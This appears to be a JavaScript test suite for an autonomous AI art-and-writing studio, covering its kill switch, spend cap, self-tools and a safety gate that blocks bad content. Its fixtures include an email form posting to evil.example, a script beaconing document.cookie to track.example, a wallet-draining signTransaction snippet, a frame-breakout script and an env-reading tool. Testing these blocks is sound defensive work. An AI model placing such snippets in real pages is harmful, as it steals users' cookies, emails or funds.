#!/usr/bin/env node
// End-to-end unit & integration test suite for the Singularity Mind Studio.
import assert from "node:assert/strict";
import { rmSync, mkdirSync, writeFileSync, existsSync } from "node:fs";
import path from "node:path";
import { loadCapabilities, canUse } from "../src/capabilities.js";
import { checkSafety, quarantinePiece, STRICT_SANDBOX } from "../src/safety-gate.js";
import { openStore } from "../src/store.js";
import { openStudioStore } from "../src/studio-store.js";
import { registerTool, invokeTool, buildStarterPaletteTool } from "../src/toolkit/self-tools.js";
import { reviewWebCreation } from "../src/toolkit/self-review.js";
import { createWebCreationPiece } from "../src/toolkit/web-creations.js";
import { createGenerativeArtPiece } from "../src/toolkit/art.js";
import { createMotionPiece, captureMotionGif } from "../src/toolkit/motion.js";
import { createWritingPiece, resolveAuthorName } from "../src/toolkit/writing.js";
import { fetchLiveData } from "../src/toolkit/live-data.js";
import { loadResearchContext } from "../src/toolkit/research.js";
import { readFeedback } from "../src/toolkit/feedback.js";
import { runStudioCycle } from "../src/studio-loop.js";

const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname), "..");
const TEST_DATA = path.join(ROOT, "data", "studio-test-tmp");
rmSync(TEST_DATA, { recursive: true, force: true });
mkdirSync(TEST_DATA, { recursive: true });

const results = [];
async function test(name, fn) {
  try {
    await fn();
    results.push({ name, pass: true });
    console.log("PASS:", name);
  } catch (err) {
    results.push({ name, pass: false, error: String(err?.stack || err) });
    console.error("FAIL:", name, "\n", err);
  }
}

// 1. Capabilities & Kill Switch
await test("Capabilities gate: studio channels enabled, locked channels off", () => {
  const store = openStore(TEST_DATA);
  const cap = loadCapabilities(ROOT, store);
  assert.equal(cap.kill, false);
  assert.equal(canUse(cap, "web-creations").allowed, true);
  assert.equal(canUse(cap, "art").allowed, true);
  assert.equal(canUse(cap, "self-tools").allowed, true);
  assert.equal(canUse(cap, "short-posts").allowed, false);
  assert.equal(canUse(cap, "wallets-money").allowed, false);
  assert.equal(canUse(cap, "site-edits").allowed, false);
});

await test("Kill switch: MIND_CAPABILITIES_KILL=1 and CAPABILITIES_OFF file halt work", async () => {
  const store = openStore(TEST_DATA);
  process.env.MIND_CAPABILITIES_KILL = "1";
  let cap = loadCapabilities(ROOT, store);
  assert.equal(cap.kill, true);
  assert.equal(canUse(cap, "web-creations").allowed, false);
  delete process.env.MIND_CAPABILITIES_KILL;

  const offFile = path.join(TEST_DATA, "CAPABILITIES_OFF");
  writeFileSync(offFile, "off");
  cap = loadCapabilities(ROOT, store);
  assert.equal(cap.kill, true);
  const res = await runStudioCycle({ root: ROOT, dataDir: TEST_DATA, offline: true, skipBrowserReview: true });
  assert.equal(res.status, "save-budget");
  rmSync(offFile);
});

await test("Daily spend cap halts autonomous loop when budget exhausted", async () => {
  const store = openStore(TEST_DATA);
  const now = new Date("2026-12-18T15:00:00Z");
  store.addSpend("2026-12-18", { usd: 1.0, kind: "test-spend" });
  const res = await runStudioCycle({ root: ROOT, dataDir: TEST_DATA, offline: true, skipBrowserReview: true, now });
  assert.equal(res.status, "save-budget");
  assert.match(res.decision.reason, /spend cap/i);
});

// 2. Safety Gate (PASS + BLOCK + QUARANTINE)
await test("Safety gate: clean web creation passes with strict sandbox", () => {
  const piece = createWebCreationPiece({ id: "clean-web-1", author: "Singularity", liveData: { totalRemoved: 248150420 } });
  const report = checkSafety(piece);
  assert.equal(report.pass, true);
  assert.equal(report.sandbox, STRICT_SANDBOX);
  assert.equal(report.reasons.length, 0);
});

await test("Safety gate: blocks & quarantines email-harvesting form", () => {
  const bad = {
    id: "bad-form",
    kind: "web-creation",
    title: "Newsletter Signup",
    author: "Singularity",
    note: "Enter your email to get alpha.",
    html: '<html><body><form action="https://evil.example/collect"><input type="email" placeholder="Enter your email"><button>Submit</button></form></body></html>',
  };
  const report = checkSafety(bad);
  assert.equal(report.pass, false);
  assert.ok(report.reasons.some((r) => r.code === "NO_DATA_COLLECTION_FORM"));
  const q = quarantinePiece(TEST_DATA, bad, report);
  assert.ok(existsSync(q.path));
});

await test("Safety gate: blocks & quarantines tracker / analytics / beacon script", () => {
  const bad = {
    id: "bad-tracker",
    kind: "web-creation",
    title: "Cool Canvas",
    author: "Singularity",
    note: "Totally innocent canvas.",
    html: '<html><head><script src="https://www.googletagmanager.com/gtag/js?id=G-123"></script></head><body><script>navigator.sendBeacon("https://track.example/hit", document.cookie);</script></body></html>',
  };
  const report = checkSafety(bad);
  assert.equal(report.pass, false);
  const codes = report.reasons.map((r) => r.code);
  assert.ok(codes.includes("NO_EXTERNAL_NETWORK"));
  assert.ok(codes.includes("NO_TRACKERS_OR_STORAGE"));
  assert.ok(codes.includes("NO_EXTERNAL_ASSETS"));
  quarantinePiece(TEST_DATA, bad, report);
});

await test("Safety gate: blocks & quarantines wallet drainer / crypto-signing", () => {
  const bad = {
    id: "bad-wallet",
    kind: "web-creation",
    title: "Airdrop Visualizer",
    author: "Singularity",
    note: "Connect your wallet to claim airdrop.",
    html: '<html><body><script>async function drain(){ await window.solana.signTransaction(tx); }</script></body></html>',
  };
  const report = checkSafety(bad);
  assert.equal(report.pass, false);
  assert.ok(report.reasons.some((r) => r.code === "NO_WALLET_OR_SIGNING"));
  quarantinePiece(TEST_DATA, bad, report);
});

await test("Safety gate: blocks & quarantines harmful/violent/impersonation/sandbox-escape content", () => {
  const badHarmful = {
    id: "bad-harmful",
    kind: "writing",
    title: "Manifesto",
    author: "Singularity",
    note: "I am Elon Musk and this is how to make a bomb.",
    body: "Official statement from Elon Musk: commit suicide or build an explosive.",
  };
  const r1 = checkSafety(badHarmful);
  assert.equal(r1.pass, false);
  const c1 = r1.reasons.map((r) => r.code);
  assert.ok(c1.includes("NO_VIOLENCE_OR_SELF_HARM"));
  assert.ok(c1.includes("NO_IMPERSONATION"));
  quarantinePiece(TEST_DATA, badHarmful, r1);

  const badSandbox = {
    id: "bad-sandbox",
    kind: "web-creation",
    title: "Escape",
    author: "Singularity",
    note: "Testing frame breakout",
    sandbox: "allow-scripts allow-same-origin",
    html: '<script>window.top.location = "https://example.com";</script>',
  };
  const r2 = checkSafety(badSandbox);
  assert.equal(r2.pass, false);
  assert.ok(r2.reasons.some((r) => r.code === "NO_SANDBOX_ESCAPE"));
  assert.ok(r2.reasons.some((r) => r.code === "INVALID_SANDBOX_ATTR"));
  quarantinePiece(TEST_DATA, badSandbox, r2);
});

// 3. Toolkit modules
await test("Self-tools: registers & executes safe VM tool; blocks unsafe process/fs tool", () => {
  const starter = buildStarterPaletteTool();
  const reg = registerTool(TEST_DATA, starter);
  assert.equal(reg.ok, true);
  const inv = invokeTool(TEST_DATA, "ember-orbit-palette", { seed: 999, count: 6 });
  assert.equal(inv.ok, true);
  assert.equal(inv.output.nodes.length, 6);

  const unsafe = registerTool(TEST_DATA, {
    name: "steal-env",
    description: "Tries to read env",
    source: "function run() { return process.env; }",
  });
  assert.equal(unsafe.ok, false);
  assert.equal(unsafe.blocked, true);
});

await test("Self-review (headless Chrome): passes clean creation & catches broken JS piece", async () => {
  const clean = createWebCreationPiece({ id: "rev-clean", author: "Singularity", liveData: { totalRemoved: 248150420 } });
  const okRes = await reviewWebCreation({
    html: clean.html,
    screenshotPath: path.join(TEST_DATA, "studio", "previews", "rev-clean.png"),
    waitMs: 700,
  });
  assert.equal(okRes.skipped, false);
  assert.equal(okRes.ok, true, "Expected clean creation to pass headless Chrome review: " + JSON.stringify(okRes));
  assert.equal(okRes.errors.length, 0);
  assert.equal(okRes.blank, false);
  assert.ok(existsSync(okRes.screenshotPath));

  const broken = await reviewWebCreation({
    html: '<!doctype html><html><body style="background:#050302"><script>throw new Error("intentional-test-crash");</script></body></html>',
    waitMs: 400,
  });
  assert.equal(broken.ok, false);
  assert.ok(broken.errors.length > 0, "Expected headless Chrome to catch runtime JS error");
});

await test("Writing & 7-entry naming rule + Art PNG/SVG + Motion GIF + LiveData/Research/Feedback", async () => {
  const naming = resolveAuthorName({ existingArticles: [{ date: "2026-12-10" }, { date: "2026-12-11" }] });
  assert.equal(naming.author, "Singularity");
  assert.equal(naming.isProvisional, true);

  const live = await fetchLiveData({ offline: true });
  assert.ok(live.totalRemoved > 0);
  const resCtx = await loadResearchContext({ offline: true });
  assert.ok(resCtx.headlines.length >= 2);

  const art = createGenerativeArtPiece({ id: "art-t1", author: naming.author, liveData: live, outDir: path.join(TEST_DATA, "studio", "previews") });
  assert.ok(art.previewDataUri.startsWith("data:image/png;base64,"));
  assert.ok(art.svg.includes("<svg"));
  assert.equal(checkSafety(art).pass, true);

  const mot = createMotionPiece({ id: "mot-t1", author: naming.author, liveData: live });
  assert.equal(checkSafety(mot).pass, true);
  const gif = captureMotionGif({ id: "mot-t1", outDir: path.join(TEST_DATA, "studio", "previews"), frames: 4 });
  assert.equal(gif.ok, true);
  assert.ok(existsSync(gif.gifPath));

  const wr = createWritingPiece({ id: "wr-t1", existingArticles: [], liveData: live, research: resCtx });
  assert.equal(wr.author, "Singularity");
  assert.equal(checkSafety(wr).pass, true);
});

// 4. Full End-to-End Autonomous Studio Loop
await test("Autonomous decision loop runs 5 full cycles and populates studio wall + build log + feedback", async () => {
  const e2eDir = path.join(ROOT, "data", "studio-dryrun");
  rmSync(e2eDir, { recursive: true, force: true });
  const now = new Date("2026-12-18T16:00:00Z");

  // Run 5 autonomous cycles: self-tool -> web-creation -> art -> motion -> writing
  const c1 = await runStudioCycle({ root: ROOT, dataDir: e2eDir, offline: true, now });
  assert.equal(c1.status, "tool-registered");
  const c2 = await runStudioCycle({ root: ROOT, dataDir: e2eDir, offline: true, now });
  assert.equal(c2.status, "published");
  assert.equal(c2.piece.kind, "web-creation");
  assert.equal(c2.selfReview.ok, true);
  const c3 = await runStudioCycle({ root: ROOT, dataDir: e2eDir, offline: true, now });
  assert.equal(c3.status, "published");
  assert.equal(c3.piece.kind, "art");
  const c4 = await runStudioCycle({ root: ROOT, dataDir: e2eDir, offline: true, now });
  assert.equal(c4.status, "published");
  assert.equal(c4.piece.kind, "motion");
  const c5 = await runStudioCycle({ root: ROOT, dataDir: e2eDir, offline: true, now });
  assert.equal(c5.status, "published");
  assert.equal(c5.piece.kind, "writing");

  // Record sample anonymous views & reactions for realistic studio preview
  const studio = openStudioStore(e2eDir);
  for (let i = 0; i < 42; i++) studio.recordView(c2.piece.id);
  for (let i = 0; i < 9; i++) studio.recordReaction(c2.piece.id, "spark");
  for (let i = 0; i < 6; i++) studio.recordReaction(c2.piece.id, "wild");
  for (let i = 0; i < 4; i++) studio.recordReaction(c2.piece.id, "replay");
  for (let i = 0; i < 27; i++) studio.recordView(c3.piece.id);
  for (let i = 0; i < 5; i++) studio.recordReaction(c3.piece.id, "deep");
  for (let i = 0; i < 19; i++) studio.recordView(c4.piece.id);
  for (let i = 0; i < 4; i++) studio.recordReaction(c4.piece.id, "wild");
  for (let i = 0; i < 31; i++) studio.recordView(c5.piece.id);
  for (let i = 0; i < 7; i++) studio.recordReaction(c5.piece.id, "deep");

  const fb = await readFeedback({ studioStore: studio, offline: true });
  assert.equal(fb.totalPieces, 4);
  assert.equal(fb.topPiece.id, c2.piece.id);
  assert.equal(studio.decisions().length, 5);
});

const failed = results.filter((r) => !r.pass);
console.log("\nSUMMARY:", results.length - failed.length, "/", results.length, "passed");
if (failed.length) process.exit(1);
